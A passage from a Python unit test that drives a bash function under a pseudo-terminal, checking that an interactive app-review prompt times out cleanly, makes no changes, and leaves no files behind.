_py() {{ case "$1" in score-rows) printf 'gimp\\t\\t  -50  gimp\\n';; review-save) cat > {saved};; esac; }}
TMPDIR={d} _offer_app_review > {out} 2>&1; echo "RC=$? GONE=$_ASK_GONE" >> {out}
""")
            start = time.time()
            subprocess.run(["timeout", "10", "script", "-qec", f"bash {drv}", "/dev/null"],
                           stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                           env={**os.environ, "TERM": "xterm", "NO_COLOR": "1"})
            text = out.read_text()
            self.assertLess(time.time() - start, 8, text)
            self.assertIn("no key in 1 s, nothing changed", text)
            self.assertIn("RC=0 GONE=true", text)
            self.assertFalse(saved.exists())
            self.assertEqual(sorted(p.name for p in Path(d).iterdir()), ["drv.sh", "out"])   # nothing left behind
